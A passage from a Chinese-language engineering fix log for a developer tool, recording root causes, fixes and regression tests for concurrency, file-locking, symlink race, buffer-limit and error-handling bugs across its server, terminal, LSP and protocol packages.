**根因**：`跑一次()` 无条件 `在飞.set(id, 项)`，没有在途重复检查；完成/失败路径也无条件 `delete(id)`，
旧请求的结果可能删掉新条目的取消路径。

**实现**：`跑一次()` 入口检测 `在飞.has(id)`，有则立即回 `fail(duplicate-id)` 并且不启动第二个 fetch；
所有清理点改用 `摘除(id, 项)`，仅当 map 里仍是自己这项才删除。请求正常完成后 ID 可再次复用。

**对抗补刀**：Claude 复审抓到 3 个 P1：① 只回 fail 不 abort 首请求，客户端会误以为失败但服务端仍在跑；② cancel→复用 ID 时旧请求迟到仍可能发 `end/chunk` 污染新请求；③ 身份清理无判据。已修：重复即 abort 前项；所有出站帧校验「未取消且 map 仍是自己」；close 也 cancel body reader。

**判据与证据**：`packages/protocol/test/client.test.ts` 新增 3 条——同 ID 在途重发只调用一次 fetch、首请求立即 abort、只回一次 `fail(duplicate-id)`；首请求完成后同 ID 可再次使用；cancel→复用后旧迟到帧不污染新请求、close 仍 abort 新请求；旧请求已在流式输出时遇重复 ID ⇒ abort+cancel，不再漏旧 chunk/end。protocol 全套 35/35。
`spec/framed-transport.md` 的载体契约补上 `duplicate-id`。

### `U-53` 并发插件开关静默丢更新（GitHub #148）✅ 已修（2026-12-08）

**报障形态**：两个不同用户插件并发 `POST /plugins/toggle`，两个都 200，但持久化 `plugins.disabled` 只剩
后一个 ID；页面下次装配把先停用的插件又装回来。

**根因**：旧实现 `停用列表(file)` 在锁外读、改本地 Set、再 `saveSettings` 写回；两个请求读到同一旧数组，
后写覆盖前写。原子替换只能防半截文件，防不了丢更新。

**实现**：生产修复已在 `3620047d` 把 `plugins.disabled` 的读改写整段收进 `updateSettings(file, ...)`；
本次把响应里的 `disabled` 改为从 `updateSettings` 返回的**已提交设置**重读，并补一条真 HTTP 并发回归。
该测试对旧形状做了变异验证：退回锁外读、延迟、写后，稳定红在 `Set{'two'} ≠ {'one','two'}`。

**判据与证据**：`packages/server/test/plugins.test.ts` 新增「两个不同用户插件并发停用」：两个响应都 200、
响应 union 含两者、settings 落盘含两者、GET /plugins 两张卡都 disabled。plugins 8/8 通过。

### `U-54` 同名 basename 的工作区切换 500（GitHub #147）✅ 已修（2026-12-08）

**报障形态**：`~/one/same` 与 `~/two/same` 两个合法目录。当前根是第一个，`POST /workspace` 切第二个
返回 500：`workspace/created 的 title 已被占用：same`。活动根没变，用户无法切到同名目录。

**根因**：切根路由用 `projectNameOf(target)`（basename）当注册表标题，而工作区标题是**全局唯一**硬约束。
旧根自动登记先占用了 `same`，目标登记再传 `same` 就被 fold 拒；路由没处理这个可预期的命名冲突。

**实现**：新增 `uniqueWorkspaceTitle`：basename 空闲用原名；冲突用 `same (父目录名)`；仍冲突递增
`same (2)/(3)…`。`ensureActiveRootRegistered` 与 `POST /workspace` 共用。并发窗口用
`createWorkspaceWithUniqueTitle` 收口：标题冲突后重新 restore 最新注册表再选下一个标题，最多重试 32 次；
其他错误不吞。切根响应的 `name` 改为已提交的 `created.title`。

**对抗补刀**：Claude 复审未发现 P0/P1，但指出两个可修 P2：改名后 `GET /workspace`/`select` 仍回旧 basename；空白目录名无判据。已修：三处显示名统一读注册表 title；补空白目录名用例；并发重试从匹配中文错误文案改成「重读最新注册表，确认标题确被占用才重试」。

**判据与证据**：`packages/server/test/workspace-lifecycle.test.ts` 新增 4 条——同 basename 切换 200、
注册表/菜单/头部标题唯一且响应名正确；注册表已有同名条目时自动登记旧根+切新根都 200；并发登记两个
同名根都落表；空白目录名归一后仍能消歧；根已登记后 `active` 占位回真实 id/title。workspace 相关面 51/51，`spec/settings.md` 决策 3 同步。

### `U-55` 并发工作区写交错：注销当前根 / rename+unregister 500（GitHub #146 复审）✅ 已修（2026-12-08）

**报障形态**：两条并发 `POST /workspaces/unregister` 同一 id，一个 200、一个 500；复审又复现两条更深的
交错：并发 `select + unregister` 会把刚切过去的**当前根**注销掉；并发 `rename + unregister` 同一 id
仍会 500。

**根因**：unregister 的 `entry` 存在性与“是否当前根”判定基于**锁外快照**；select 的 `switchRoot` 与
注册表写不共享串行边界。rename 直接 `await log.rename()`，并发注销后 fold 抛“指向未登记 id”直达 500。

**实现**：按注册表文件的**可重入全局写链**覆盖四条写路由（按路径切根、按 id 切根、改名、注销）以及
`GET /workspaces`/`GET /sessions` 触发的自动登记；rename/unregister 失败统一重读最新注册表——id 已不在
活跃表 ⇒ 404 not-found；目标标题已被别人占用 ⇒ 409 conflict；写锁超时等已知冲突交给 `classifiedErrorResponse`
⇒ 409 busy；分类不认识才继续上抛。当前根判定与注销、自动登记与改名因此不再交错。

**判据与证据**：`packages/server/test/workspace-lifecycle.test.ts` 新增 6 条——并发注销一个 200/一个 404；
当前根注销 409；并发 select+unregister 后当前根仍登记；并发 rename+unregister 不 500（rename 要么 200
要么 404）；自动登记与 rename 并发只许 200/409（不许 500）；手动持注册表锁时 unregister 回 409 busy 且条目不动。workspace 相关面 57/57，
`spec/workspace.md` 的注销口径补「并发已注销也 404」。

### `U-56` 并发 forget 双写 invalidate（GitHub #145）✅ 已修（2026-12-08）

**报障形态**：两个进程/实例对同一个 key 并发 `forget()`。两边都通过锁外检查，随后各自拿到锁、追平磁盘、
追加 `memory/invalidate`；日志出现两条成功失效事件，两个调用方都以为自己是唯一的封口者。

**根因**：存在性、人格隔离、`isCurrentFact`、`supersededBy` 完整性四类校验都在 `带记忆锁` 之外；
锁内只做 `追平盘上()` 以计算 seq，没有用刷新后的投影重新校验。跨进程锁只保护 seq/append，不保护业务前提。

**实现**：四项校验抽成 `校验可失效` 闭包。锁外追平后先跑一次快速失败；拿到锁、追平磁盘后再跑同一闭包，
后到者看到 `invalidatedAt` 已置位 ⇒ 抛“已失效”，不落第二条事件。人格隔离与取代链完整性同样在锁内复验。

**判据与证据**：`packages/memory/test/memory.test.ts` 新增一条双实例 + 手动锁屏障的确定性并发判据：
两个 `forget()` 都先在锁外排队，释放锁后只有一个 fulfilled、另一个 reject（含“已失效”），重开日志只有
一条 `memory/invalidate`。memory 全套 213/213，`spec/a4-memory.md` 并发边界同步。

### `U-57` 真实多进程记忆锁重复 seq（GitHub #144）✅ 已修（2026-12-08）

**报障形态**：8 个真实独立 Node 子进程各写 10 条 `memory/write`，50 轮压力中偶发 `seq` 重复
（如 1,2,3,4,4,5…），80 条 key 都在但唯一序号不变量已破。

**根因（两层）**：①记忆日志自己实现 `open(<file>.lock,'wx') + mtime` 锁，陈旧判定只按 mtime、接管
直接 unlink，活锁持有者最后又无条件 unlink 同路径锁——可能误删活锁并级联双持；②即使锁正确，
`restore()` 先读日志、后 stat 记 `已知字节`，读期间别的进程追加会被算进水位但不在 events 里，
下一次 `追平盘上()` 误判已同步，按旧末条算 seq。

**实现**：`带记忆锁` 改为复用 core 的 `withFileLock`：owner token + 进程启动标识 + 原子接管目录，
只删自己那把锁；活进程永不按 mtime 误接管；等待上限 5s。`loadEventLines` 增 `onSnapshot(bytes)`：无残行=读到的字节，残行=截断后的有效前缀。`MemoryLog`/`WorkspaceLog`
的 restore/追平水位都用这个值；追加或截断都会让下一次 `当前.size !== 已知字节` 并重放。

**判据与证据**：新增三条——`concurrency.test.ts`：活 pid 的锁即使 mtime 超 10s 也不接管；8 个真实
Node 子进程各写 10 条，80 条事件 `seq=1..80` 唯一连续、80 个 key 齐全（连跑 5 轮全绿）。
`restore-race.test.ts`：三条确定性竞态——restore 读后追加 ⇒ seq 1,2,3；refresh 重放期间追加 ⇒ seq 1..4；
残行修复后等长回填 ⇒ seq 1..4。memory 全套 218/218，`spec/a4-memory.md` 同步锁与水位语义。

### `U-58` 静态挂载 symlink TOCTOU 可读根外文件（GitHub #143）✅ 已修（2026-12-08）

**报障形态**：public 静态挂载下，工作区进程不断用 rename 把 `pivot.txt` 在“根内安全文件”和“根外 secret”
之间替换。真实 HTTP 700 次请求中命中一次 200，回吐 `STATIC_OUTSIDE_SECRET`。

**根因**：`resolveStaticTarget` 只做 realpath/stat 校验并返回**路径字符串**；`readStaticFile` 随后再按路径
`open`，插件资产的 `servePluginAsset` 也是校验后 `stat` + `createReadStream(path)`。校验与打开之间 symlink
被替换，最终 fd 指向根外。

**实现**：新增 `openVerifiedStaticFile(file, root)`：
1. `O_NONBLOCK` 打开候选；
2. `fstat(fd)` 必须普通文件；
3. `realpath(file)` 必须仍在 `root` 真身内；
4. `stat(real).dev/ino` 必须等于 fd 的 identity。
返回 handle，后续**只准从这个 fd 读**。`readStaticFile` 用 fd 整读；插件资产 Range 用
`FileHandle.createReadStream`，不再按路径二次解析。所有生产调用方都传挂载根。

**判据与证据**：`packages/server/test/static.test.ts` 新增确定性判据：内部软链先读成功；`resolveStaticTarget`
通过后把 pivot 换成根外 symlink，`readStaticFile` 必须拒绝且不回 secret。静态/插件/Web 核心面 49/49（完整相关面 119 条中既有 SSE 取消抖动 1 条，单跑绿），
`spec/web-static.md` 与 `spec/plugin-page.md` 同步 fd 身份复核语义。

### `U-59` 工作区文件面 symlink TOCTOU 越界读/泄露元数据（GitHub #142）✅ 已修（2026-12-08）

**报障形态**：工作区 `pivot.txt` 在“根内安全文件”和“根外 secret”之间原子换链。真实 HTTP `/file`
500 次请求中第 68 次回吐 `OUTSIDE_SECRET`；`/file/raw` 700 次第 1 次回原始字节；`/file-version`
1000 次第 228 次泄露外部文件 `size=38`。

**根因**：`resolveWorkspacePath` 用 realpath 做包含判定并返回**路径字符串**；随后
`readWorkspaceText`/`readWorkspaceBytes` 按路径 `open`，`statWorkspaceVersion` 按路径 `stat`。
校验与使用之间 symlink 被 rename 替换，二次解析落到工作区外。

**实现**：三条面统一先过路径门，再调 `openVerifiedStaticFile(file, root)` 拿身份复核过的 fd：
文本/原始字节只从 fd 读；版本探针用 fd 的 fstat（size/mtime）；不再按路径二次 open/stat。
错误映射：fd 非普通文件 ⇒ 400 not-regular-file，其余打不开/身份不符 ⇒ 404 not-found。

**判据与证据**：`packages/server/test/files.test.ts` 新增真实 HTTP 原子换链压力——`/file`、`/file/raw`、
`/file-version` 各 120 轮，不得返回 `OUTSIDE_SECRET`、不得 500、版本不得等于外部文件尺寸。
files/static/tool-assembly 38/38，`spec/web-files.md` 路径门补 fd 身份复核。

### `U-60` CLI policy check 尾部 `--profile` 缺值静默回落 env（GitHub #141）✅ 已修（2026-12-08）

**报障形态**：`DALUO_PROFILE=read-only daluo policy check 'echo hi' --profile` 返回 exit 0，
打印“档位 read-only、放行”的完整预检结论。调用者以为显式指定了 profile，实际尾部 flag 被忽略。

**根因**：`取值(args, '--profile')` 只做 `indexOf` 再取 `args[i+1]`，无法区分“没给这个 flag”和
“flag 存在但无值”；后续 `指定 !== undefined` 才校验，于是尾部缺值默默回落环境变量。

**实现**：新增 `解析参数()`，按位置消费 `--profile <值>` 与 `--profile=<值>`：
尾部缺值、下一项是 flag、等号后空值都返回 `--profile 缺值` 并走 `EXIT.input`（42）；
命令位置独立记录，命令值恰好等于档位名不会被当作 profile 值吞掉。

**判据与证据**：CLI 参数面新增四类缺值、未知选项、`--` 分隔、命令=`read-only` 的合法用例，以及真 `run.ts` 子进程：
`DALUO_PROFILE=read-only` + 尾部 `--profile` ⇒ exit 42、stdout 无“权限预检/结论”。
CLI 参数相关面 20/20，`spec/policy.md` 同步。

### `U-61` external-subagent stdout 单行无界增长（GitHub #140）✅ 已修（2026-12-08）

**报障形态**：外部 agent 先写 32 MiB 单行 stdout、再写终态行。`runExternal` 返回成功，但第一行
33,554,432 字符被完整拼进 `pending`——未换行前内存无界增长。

**根因**：stdout handler 只按 `\n` 分行，`pending += chunk` 没有单行字节预算；stderr 有 2KB 尾部限制，
stdout 没有对应资源预算。

**实现**：新增 `MAX_STDOUT_LINE_BYTES = 1_000_000`。stdout 半行缓冲按 UTF-8 字节累计；超过上限立即：
清空缓冲与计数、杀整棵进程树、`settle({ok:false,category:'invalid-result',detail:'stdout 单行超过…'})`，
后续 data 直接丢弃。结算不等待 `'close'`，不会因超长流继续占用内存或墙钟。

**判据与证据**：`packages/plugin-external-subagent/test/external-subagent.test.ts` 新增真子进程用例：
写 `MAX+1` 字节单行后再写 `END` 终态，结果必须是 `invalid-result`、detail 含“单行超过”、且 5s 内结束
（证明不是等 32MiB 写完或 timeout）。另补三条：1.5MB 单行且进程常驻必须早停而非 timeout；30 万 emoji
（1.2MB UTF-8）必须按字节早停；恰好 1MB 的合法行必须成功（边界是 `>`）；已收到成功终态后出现超大尾行仍报成功；
abort/timeout 先发生、随后才超限时仍按 aborted/timeout 结算；无换行分支恰好 1MB 边界放行；
超限后孙进程心跳停止（整树已杀）。external-subagent 全套 53/53。

### `U-62` 终端并发 send 覆盖共享等待（GitHub #139）✅ 已修（2026-12-08）

**报障形态**：同一 TerminalSession 同时发两条 send。两个命令连续写入同一 stdin，但 `active/sentinelWait`
只有一个；第二次覆盖第一次的回调。结果第一条等满 timeout，第二条提前拿到共享哨兵，输出互相串收。

**根因**：`send()` 没有并发门；注释写“同时只允许一次”但代码没执行。另有一层：`ingest()` 在提示符标记
分支里也触发 `sentinelWait`，上一条命令迟到的 PROMPT_COMMAND 标记会把下一条 send 提前结在半截回显上
（完整 terminal 套件负载下稳定复现 `dsh> ec`）。

**实现**：`send()` 在写 stdin **之前**检查 `active !== null`，有在途 send/等待就抛具名
`TerminalSendBusyError`；terminal tool 捕获并返回 `kind:'error'`。每 send 生成唯一 token，哨兵命令带上它；
只有 token 匹配才结该 send，迟到哨兵不串扰。提示符**不结 sentinel 等待**。`waitForPrompt()` 在 send 在飞时
立即忙，不能清共享等待。send 等哨兵期间**禁用 inferred_idle**；会话已退出时 send/waitForPrompt 立即返回 `session_exit`，
不空等 timeout；`cancel()` 显式结算为 `cancelled`（SIGINT 会丢哨兵，不能干等），且只有 active 属于该操作时才生效；
哨兵 token 用随机值不可猜，同一块多枚 token 都保留，命令伪造假哨兵也不能提前结。
dispose 一开始就置 closed，宽限到期也不影响 send/waitForPrompt 快返；管道档（强制 loadPty=null、shellArgs=`-c 'exec sleep 60'`）dispose 绕过 closed 强制发 SIGTERM/SIGKILL，
真进程探活确认无孤儿，不靠 stdin EOF 自己退；PTY 宽限到期同样升级 SIGKILL；dispose 前快照全部后代，前台 sleep/vim/npm 不留孤儿。
外部 SIGINT 显式 cancelled；提示符状态记在 atPrompt 供后到 waitForPrompt 立即命中；
readOutput 以别的 token 哨兵的**归一化后**块内偏移切 delta（CRLF 变短也准），同块只保留 B 段。
管道 dispose 也快照后代，shell 先退时补 SIGKILL，不留后台孤儿。

**判据与证据**：`packages/terminal/test/session.test.ts` 真 PTY：第一条 send 在飞时第二次立即抛
`TerminalSendBusyError`，第一条 `stdin_read` 且 viewport 含 A，B 从未执行；第一条落定后 C 可正常发送。
`terminal-tool.test.ts`：第二条工具调用返回 `kind:'error'` 且含“上一条操作”，第一条成功。另有：甲超时后
迟到哨兵不得提前结丙（丙必须真输出 101）、send 在飞时 waitForPrompt 抛忙、long-silent 命令不被 idle 提前结、
已退出会话 send/waitForPrompt 立即 session_exit、cancel 立即 cancelled、旧句柄 cancel 不得打断新 send、
sanitizer 同块多枚 token 全保留。terminal 全套 63/63（连跑 3 次），`spec/web-terminal.md` 同步。

### `U-63` 终端 closed session send 仍等满 timeout（GitHub #138）✅ 已修（2026-12-08）

**报障形态**：`TerminalSession.create({ timeoutMs: 400 })` → `dispose()` → `send('echo hi')`。
`write()` 因 closed 静默 no-op，但 `send()` 已经先建好等待，最终等满 400ms（线上缺省 30s）才以
`session_exit` 返回。

**根因**：`send()` 无条件调用 `waitForReadiness()`；该函数只靠超时回调发现 `state.kind === 'exited'`。
关闭状态没有在“创建等待之前”被检查。

**实现**：该问题已在 #139 的 `be9721ee` 一并修复——`send()` 在建等待前检查
`this.state.kind !== 'running' || this.closed`，直接返回已落定操作（`waitReason: 'session_exit'`）；
`waitForPrompt()` 同样快返。没有新的生产代码改动。

**判据与证据**：真实模块脚本复现得到 `elapsed=0 / session_exit / exited`；
`packages/terminal/test/session.test.ts` 的 #138/#139 用例显式断言 `sessionStatus.kind='exited'`，
并验证显式 400ms 与缺省 timeout 的第二次 send 都 <100ms；`waitForPrompt` 也 <100ms。
terminal 全套 63/63，`spec/web-terminal.md` 同步，复盘见 `postmortem/0040`。

### `U-64` rawSnapshotMaxBytes 用 UTF-16 slice 导致 emoji 快照超限（GitHub #137）✅ 已修（2026-12-08）

**报障形态**：`rawSnapshotMaxBytes: 128` 的真 PTY 会话输出 300 个 emoji 后，
`Buffer.byteLength(rawSnapshot())` 实测 248、字符数 128——字节预算被 UTF-16 code unit 当成单位。

**根因**：`ingestRaw()` 在超限时执行 `this.rawBuffer.slice(-max)`。`String.slice` 数的是 UTF-16
code unit，不是 UTF-8 字节；emoji/中文会按 1 个 unit 计但占 4/3 字节，且可能从代理对中间切开。

**实现**：新增 `trimRawSnapshot(text, maxBytes)`：`Buffer.from(text,'utf8')` 后从字节尾部取
`maxBytes`，起点若落在 `10xxxxxx` 续字节上就后移到下一个字符起点，再 `toString('utf8')`；
保留原有“从下一个换行之后开始”的展示口径。`ingestRaw` 只调用它，不再用 `String.slice` 做预算。

**判据与证据**：纯函数对 `max=0..20` 逐值断言 `Buffer.byteLength <= max`、`isWellFormed()` 为真、结果是原文本尾部；
另钉恰等上限、换行后起留、非整数向下取整、NaN 钳 0、孤立代理修成 well-formed。真 PTY 输出 300 个 emoji，
`rawSnapshot()` 字节数 <=128 且 well-formed。
terminal 全套 65/65，`spec/web-terminal.md` 同步，复盘见 `postmortem/0041`。

### `U-65` LSP close→open 后旧 child 延迟 exit 把新连接标死（GitHub #136）✅ 已修（2026-12-08）

**报障形态**：同一个 `LspStdioClient` 上 `open()` → `close()` → `open()`。新连接健康为「就绪」；
旧 stdio server 收 SIGTERM 后延迟 300ms 才真正退出，旧 child 的 `exit` 事件把共享 `opened` 置 false、
写入 `退出原因`，健康变成「死了（子进程退出 code=0）」，尽管新 child 仍在运行。

**根因**：`open()` 给每个 child 注册的回调都直接改实例级状态，没有校验事件来自**当前** child。
旧 child 的 `exit`/`error` 还会 `failAll()` 新连接的在飞请求；旧 stdout 数据也会污染共享收流缓冲。

**实现**：stdout/stderr/error/exit 四个回调统一先判 `this.child === child`，不符直接忽略；
`open()` 在挂新 child 时清空 `buf`；open 失败时也只关自己的 child。`close()` 仍把 `this.child` 置空并 kill 旧进程，但旧进程之后的
延迟事件不再有资格改写新状态。

**判据与证据**：新增 `packages/lsp/test/stale-exit.test.ts`：真实 Node stdio server 在 SIGTERM 后
延迟 300ms 退出并在退出前写半帧；close→open 后记录新 pid，等 600ms 再断言健康仍「就绪」且 pid 不变、
新连接 request 仍兑现。另有用例先让第一代 child 留下永不完整的帧，重开必须清 buf 后仍能握手+请求；
第一代握手卡住并发重开时，第一代失败不得关掉第二代；并发两次 open 必须等同一握手。
LSP 全套 62/62（连跑 3 次），`spec/c3-lsp.md` 同步，复盘见 `postmortem/0042`。

### `U-66` LSP 未结束帧前缀绕过 MAX_FRAME_BYTES（GitHub #135）✅ 已修（2026-12-08）

**报障形态**：真实 stdio server 完成 initialize 后写 20MiB 的 `X`，从不发送 `\r\n\r\n`。
客户端健康仍「就绪」，内部缓冲达到 20,971,520 字节，超过 `MAX_FRAME_BYTES = 16MiB`。

**根因**：`onData()` 先找帧分隔符，找不到就直接 `return`。`Content-Length` 的 `MAX_FRAME_BYTES` 检查
只在已经识别出合法帧头之后才执行，因此未结束前缀/垃圾流不经过任何预算判断，可以无限 `Buffer.concat`。
超长帧头本身也没有上限。

**实现**：新增 `protocolViolation(reason)`：记坏帧日志、写入退出原因、清空 `buf`、kill 当前 child。
`onData` 在两种情况下调用它：① 找不到分隔符且 `buf.length > MAX_FRAME_BYTES`；② 分隔符 index 本身
超过 `MAX_FRAME_BYTES`。原有 Content-Length 超限分支也复用同一 helper，行为统一。

**判据与证据**：`packages/lsp/test/lsp.test.ts` 新增真实 stdio server：initialize 后先写恰好
`MAX_FRAME_BYTES` 的 `X`（仍就绪），300ms 后再多 1 字节且永不发分隔符 ⇒ 健康变「死了」、日志含
“坏帧…分隔符”、在飞请求当场以“协议违规”失败（server 延迟 1.5s 退出，排除等 exit）。另有超长帧头用例，并等 exit 后断言健康原因仍是“坏帧”。
LSP 全套 64/64（连跑 3 次），`spec/c3-lsp.md` 同步，复盘见 `postmortem/0043`。

### `U-67` `tools --json` stdout 被飞书 SDK/插件日志污染（GitHub #134）✅ 已修（2026-12-08）

**报障形态**：`node packages/cli/src/run.ts tools --json` 的 stdout 前后夹着
`[info]: [ 'event-dispatch is ready' ]` / `[info]: [ '[ws]', 'ws client ready' ]`，整段无法 `JSON.parse`；
插件装载状态本身走 stderr，但 SDK 直写 stdout。

**根因**：`run.ts` 的 `tools` 分支没有安装任何 stdout 隔离；`tools.ts` 又用 pretty 多行 JSON，
不能直接套用 `run` 的逐行 guard（每行单独不是合法 JSON 文档）。

**实现**：新增 `installStdoutQuarantine`：隔离期间 `process.stdout.write` **全部**改道 stderr，并透传
encoding/callback（异步触发回调，避免 SDK 挂起）。`tools --json` 把 JSON 先在内存收集，用**安装隔离前**
捕获的原始 write 一次性写回；成功后隔离**保持到进程结束**，所以 JSON 之后的异步 SDK 日志也进 stderr。
JSON 输出改为单行紧凑格式。这样连“看起来像 JSON 对象”的日志也只能进 stderr。

**判据与证据**：新增真 CLI e2e：探针插件在 `apply` 里同时 `console.log` 普通日志和
`process.stdout.write(JSON.stringify(...))` 假 JSON 日志；另用 NODE_OPTIONS 预载 beforeExit fixture
在 JSON 写完后再写两类延迟日志。`tools --json` 返回 0，stdout 可整体 `JSON.parse`、含 `probe_tool`，
不含同步/延迟噪声；噪声全部出现在 stderr。CLI 相关面 17/17，
`spec/cli-stdout-guard.md` 同步，复盘见 `postmortem/0044`。

### `U-68` LSP close 期间握手完成会复活 client / 留孤儿（GitHub #133）✅ 已修（2026-12-08）

**报障形态**：真实 server 延迟 400ms 回 initialize。`ensure()` 后 25ms 调 `close()`，close 返回时健康
`未起`；400ms 后原 ensure 完成，健康又变 `就绪` 且 PID 存活。close→reopen 时第一代 PID 成为孤儿。

**根因**：`ensure()` 在局部变量 `c` 上 `await c.open()`，成功后**无条件** `this.client = c`。
`close()` 只清 `this.opening` 和当前 `this.client`，看不到尚未发布的局部 client；也没有代次/取消标志
阻止 late completion 发布。

**实现**：`LspServer` 增加 `generation`；`close()` 自增并清 opening/client。`ensure()` 捕获启动时的
generation，late open 成功后若 `generation !== this.generation`，立即 `c.close()` 并拒绝
（`LSP 初始化已取消（连接已关闭）`）；成功发布只发生在代次仍匹配时。opening 的收尾用身份比较，
close→reopen 后旧 opening 不能清掉新的；openingClient 让 close 能立刻关掉尚未发布的在飞 client。

**判据与证据**：`packages/lsp/test/close-during-init.test.ts` 用真实 stdio server（延迟 400ms 回
initialize）：
① close-only：close 后旧 opening 必失败，等握手完成后健康仍 `未起`，旧 PID 已死；
② close→reopen：新 PID 就绪，旧 ensure 失败，旧 PID 已死且不会被 re-publish；
③ 永不回 initialize：close 也在 300ms 内杀掉在飞 client；④ 第三代 ensure 共享第二代握手（spawn 只有 2 个）。
LSP 全套 68/68（连跑 3 次），`spec/c3-lsp.md` 同步，复盘见 `postmortem/0045`。

### `U-69` 并发 `/settings` 局部更新互相覆盖（GitHub #132）✅ 已修（2026-12-08）

**报障形态**：真实 HTTP 并发 `POST /settings {"theme":"dark"}` 与 `{"fontSize":22}`。两次都 200，
但最终文件只剩一个键；fontSize 归一为 18 属正常范围规则，丢失另一个键才是缺陷。

**根因**：每个请求先独立 `loadSettings` 得到旧快照，再 `setSetting` + `saveSettings` 原子替换整份 JSON。
原子写只保证文件不半截，不串行化读改写事务；后一个 rename 覆盖前一个键。

**实现**：该缺陷已由 `3620047d` 的生产修复覆盖——所有 settings 写点统一走
`updateSettings(file, mutate)`：`withFileLock(file)` 内完成 load → mutate → save，并发 patch 基于前一个结果。
本次没有新的生产代码改动，只补 #132 原样最小场景的专项回归。

**判据与证据**：`packages/server/test/side-file-concurrency.test.ts` 新增：
连续 5 轮，每轮先删除设置文件，再并发发 `theme` 与 `fontSize:22` 两个请求；每轮两个 200，
最终 `ui.theme='dark'` 且 `ui.fontSize=18` 两键俱在。侧文件并发全套 6/6（连跑 3 次），
`spec/settings.md` 已写明并发更新必须都保留，复盘见 `postmortem/0046`。

### `U-70` 并发 `/reminders` 新增静默覆盖另一条（GitHub #131）✅ 已修（2026-12-08）

**报障形态**：真实 HTTP 并发新增 `id=a` 与 `id=b` 两条提醒，两次都 200，但 `reminders.json`
最终只保留 a。

**根因**：`/reminders` 每个写动作各自读取整表、在内存中追加、原子替换整文件。原子写只防半截，
不串行化读改写事务；两个请求都从空表开始时，后写覆盖先写。

**实现**：该缺陷已由 `3620047d` 的生产修复覆盖——提醒的每个写动作统一走 `改提醒`：
`withFileLock(提醒路径())` 内完成读整表 → 改 → 原子写整表。POST 新增、DELETE、ack 共用同一锁。
本次没有新的生产代码改动，只补 #131 原样最小场景的专项回归。

**判据与证据**：`packages/server/test/side-file-concurrency.test.ts` 新增：连续 5 轮，每轮删除
`reminders.json` 后并发新增 a/b；每轮两个 200，最终提醒 id 排序必须恰为 `['a','b']`。
原有六 id 并发与 DELETE/ack 混跑判据继续保留。侧文件并发全套 7/7（连跑 3 次），复盘见
`postmortem/0047`。

### `U-71` 并发 `/read-position` 更新静默丢失其他会话读位（GitHub #130）✅ 已修（2026-12-08）

**报障形态**：真实 HTTP 并发更新 `a.jsonl` / `b.jsonl` 两个会话读位，两次都 200，但
`read-positions.json` 最终只保留其中一个；连续五轮交替丢失 a 或 b。

**根因**：`/read-position` 每个请求同步读取整表、在内存合并自己那条、异步原子替换整文件。
原子 rename 只防半截，不串行化“读旧值 → 合并 → 替换”的事务；并发请求都从空表出发，后写覆盖先写。

**实现**：该缺陷已由 `3620047d` 的生产修复覆盖——读位写动作在
`withFileLock(读位文件(configDir()))` 内完成读取 → 合并 → 原子写。本次没有新的生产代码改动，
只补 #130 原样最小场景的专项回归。

**判据与证据**：`packages/server/test/side-file-concurrency.test.ts` 新增：连续 5 轮，每轮删除
`read-positions.json` 后并发更新 a/b；每轮两个 200，最终 sessions 键必须恰为
`['a.jsonl','b.jsonl']`。原有六会话并发用例继续保留。侧文件并发全套 8/8（连跑 3 次），
复盘见 `postmortem/0048`。

### `U-72` 并发 workspace rename 同名返回 500 而非 409（GitHub #129）✅ 已修（2026-12-08）

**报障形态**：两个已登记工作区 a/b 并发 `POST /workspaces/rename` 为同一个 title。稳定一条 200，
另一条 500 `internal`，错误文案是 `WorkspaceLog: workspace/renamed 的 title 已被占用：same`。

**根因**：路由先在请求内存快照上做重名预检查，两个请求都通过；随后锁内第二次 `WorkspaceLog.rename`
由 fold 正确拒绝，但异常未映射成 conflict，冒到统一兜底成了 500。

**实现**：该缺陷已由 `fd52617c` 的生产修复覆盖——rename/unregister 等写路由进程内串行，写失败统一走
`并发写错误`：重读最新注册表；若目标消失 ⇒ 404，若 title 被其他项占用 ⇒ 409 `conflict`，
锁占用等已知错误交给统一分类，未知错误才 500。本次没有新的生产代码改动，只补 #129 原样专项回归。

**判据与证据**：`packages/server/test/workspace-lifecycle.test.ts` 新增 5 轮：每轮先把 a/b 改成各自
旧名，再并发把两者改成同一新名；必须一个 200、一个 409 且 code=`conflict`，绝无 500；注册表恰有
一项占新名，失败方保持旧名。workspace-lifecycle 全套 19/19（连跑 3 次），复盘见 `postmortem/0049`。

### `U-73` POPO 回复投递失败被吞，handleEvent 仍成功（GitHub #128）✅ 已修（2026-12-08）

**报障形态**：模型回合成功后 `sendText()` 抛平台错误。`PopoBridge.reply()` 只写 `lastError` 并吞掉异常，
`handleEvent()` 仍 resolved `undefined`；平台 at-least-once 重投因此不会发生，用户没收到回复却被当作成功。

**根因**：两层吞错叠加：① `reply()` catch 后不 rethrow；② `handleEvent()` 的串行队列 `.catch` 把本次处理
错误也吞成 resolved。长连接只能看到“处理成功”，不会释放 `messageId`。

**实现**：`reply()` 记录 `lastError`/日志后**重新抛出**；`process()` 只把 chat/state 阶段的错误转成失败提示，
**模型回复投递失败直接上抛**；`handleEvent()` 用单独的 settled 链保持队列可继续，但返回原始 `run`，
因此本次失败会 reject。命令、审批应答、非文本回执路径同样受益。

**判据与证据**：`packages/plugin-popo-channel/test/bridge.test.ts` 新增：`sendText` 首次抛
`platform unavailable` ⇒ `handleEvent()` reject、`bridge.error` 可见、确实尝试过投递；同会话下一条消息
仍能正常处理（队列不中毒，chat 调用两条）。POPO 全套 112/112（连跑 3 次），`spec/popo-channel.md` 同步，
复盘见 `postmortem/0050`。

### `U-74` 协议握手版本不符后连接与回调未释放（GitHub #127）✅ 已修（2026-12-08）

**报障形态**：真实 `createClient` + `attachFramedCarrier`，载体版本 2、客户端版本 1。
`ready()` 按预期 reject，但底层 `ByteTransport.close()` 调用次数为 0；连接仍在，后续入站帧仍会触发客户端处理。

**根因**：`client.ts` 的 `hello` 版本不符和 `hello_error` 分支只调用 `握手拒?.()`，没有走 `致命()`。
`致命()` 才会设置关闭状态、失败在飞请求、关闭 transport；握手失败没有进入协议终态。

**实现**：两个分支都改走 `致命(error)`；`致命()` 改为幂等（只结算一次），统一 reject 握手、清握手
resolver、失败并清空在飞请求、关闭 transport。`收字节` 在已关后直接丢弃后续帧；`close()` 也复用同一
致命路径，避免 onClose 二次结算。

**判据与证据**：`packages/protocol/test/client.test.ts` 两条真实双工判据：
① 载体回 `hello_error` ⇒ ready reject、transport 只 close 一次、后续 fetch 不再到达载体；
② 裸端在握手期直接回错版本 `hello` ⇒ 同样 close 一次，之后自行 `close()` 幂等。
protocol 全套 39/39（连跑 3 次），`spec/framed-transport.md` 同步，复盘见 `postmortem/0051`。

